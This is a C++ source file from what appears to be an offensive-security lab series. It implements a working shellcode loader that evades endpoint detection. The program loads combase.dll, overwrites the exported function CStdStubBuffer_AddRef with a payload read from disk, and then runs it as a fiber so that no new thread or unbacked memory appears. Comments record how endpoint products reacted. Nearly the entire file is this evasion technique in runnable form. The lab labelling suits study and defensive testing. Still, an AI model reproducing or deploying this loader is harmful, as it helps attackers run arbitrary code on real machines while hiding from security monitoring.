// ===========================================================================
// 2B.2  Module Stomping + Fiber Execution (Part 2B combination)
//       Educational / authorized lab use only.
//
// Fiber execution (1.4) never creates a thread; module stomping (2.1) removes
// the unbacked-memory tell. Combined (PDF 2B.2): execution happens as a fiber
// whose start address is INSIDE file-backed combase.dll — no new thread, no
// new kernel object, fully user-mode scheduling.
//
// PDF 2B.2.3 results: with the messagebox payload the MessageBox call stack
//   shows combase.dll; with calc.bin "no alert except AI ALERT".
//
// BUILD:  cl /EHsc /W4 2B_2_stomping_fiber.cpp /Fe:2B_2_stomping_fiber.exe
// RUN:    2B_2_stomping_fiber.exe [message.bin]
// PAYLOAD NOTE (same as 1.4): use message.bin when you want to inspect with
//   System Informer (calc.bin's ExitProcess ends everything from inside the
//   fiber). A fiber that RETURNS has nowhere to go — the raw shellcode never
//   calls SwitchToFiber back to the main fiber — so treat "payload returns"
//   as process end.
// ===========================================================================

#include "common.h"

static const char* kDecoyModule   = "combase.dll";
static const char* kSacrificeFunc = "CStdStubBuffer_AddRef";

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "message.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Part A: stomp the sacrificial function (same steps as 2.1) --------
    HMODULE hModule = LoadLibraryA(kDecoyModule);
    if (!hModule) {
        std::cerr << "[-] LoadLibraryA(\"" << kDecoyModule << "\") failed: "
                  << GetLastError() << "\n";
        return 1;
    }
    PVOID pTarget = reinterpret_cast<PVOID>(GetProcAddress(hModule, kSacrificeFunc));
    if (!pTarget) {
        std::cerr << "[-] GetProcAddress(\"" << kSacrificeFunc << "\") failed: "
                  << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] " << kSacrificeFunc << " at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pTarget) << std::dec << "\n";

    DWORD dwOldProtection = 0;
    if (!VirtualProtect(pTarget, payload.size(), PAGE_READWRITE, &dwOldProtection)) {
        std::cerr << "[-] VirtualProtect(RW) failed: " << GetLastError() << "\n";
        return 1;
    }
    memcpy(pTarget, payload.data(), payload.size());
    DWORD dwRestored = 0;
    if (!VirtualProtect(pTarget, payload.size(), dwOldProtection, &dwRestored)) {
        std::cerr << "[-] VirtualProtect(restore) failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] " << kDecoyModule << " stomped with " << payload.size()
              << " bytes\n";

    // ---- Part B: run the stomped function as a fiber (same steps as 1.4) ---
    LPVOID pMainFiber = ConvertThreadToFiber(nullptr);
    if (!pMainFiber) {
        std::cerr << "[-] ConvertThreadToFiber failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Main thread converted to fiber 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(pMainFiber) << std::dec << "\n";

    // The fiber start address is the stomped function inside combase.dll.
    LPVOID pPayloadFiber = CreateFiber(0,
        reinterpret_cast<LPFIBER_START_ROUTINE>(pTarget), nullptr);
    if (!pPayloadFiber) {
        std::cerr << "[-] CreateFiber failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Payload fiber created — start address inside "
              << kDecoyModule << "\n";

    std::cout << "[i] Switching to payload fiber (execution now: fiber on "
              << "file-backed combase.dll memory)\n";
    SwitchToFiber(pPayloadFiber);

    // Only reachable if the payload switched back to us — raw shellcode never
    // does, so in practice the process ends inside the payload (calc:
    // ExitProcess; message: return-from-fiber crash after the MessageBox).
    std::cout << "[+] Back on the main fiber\n";
    return 0;
}
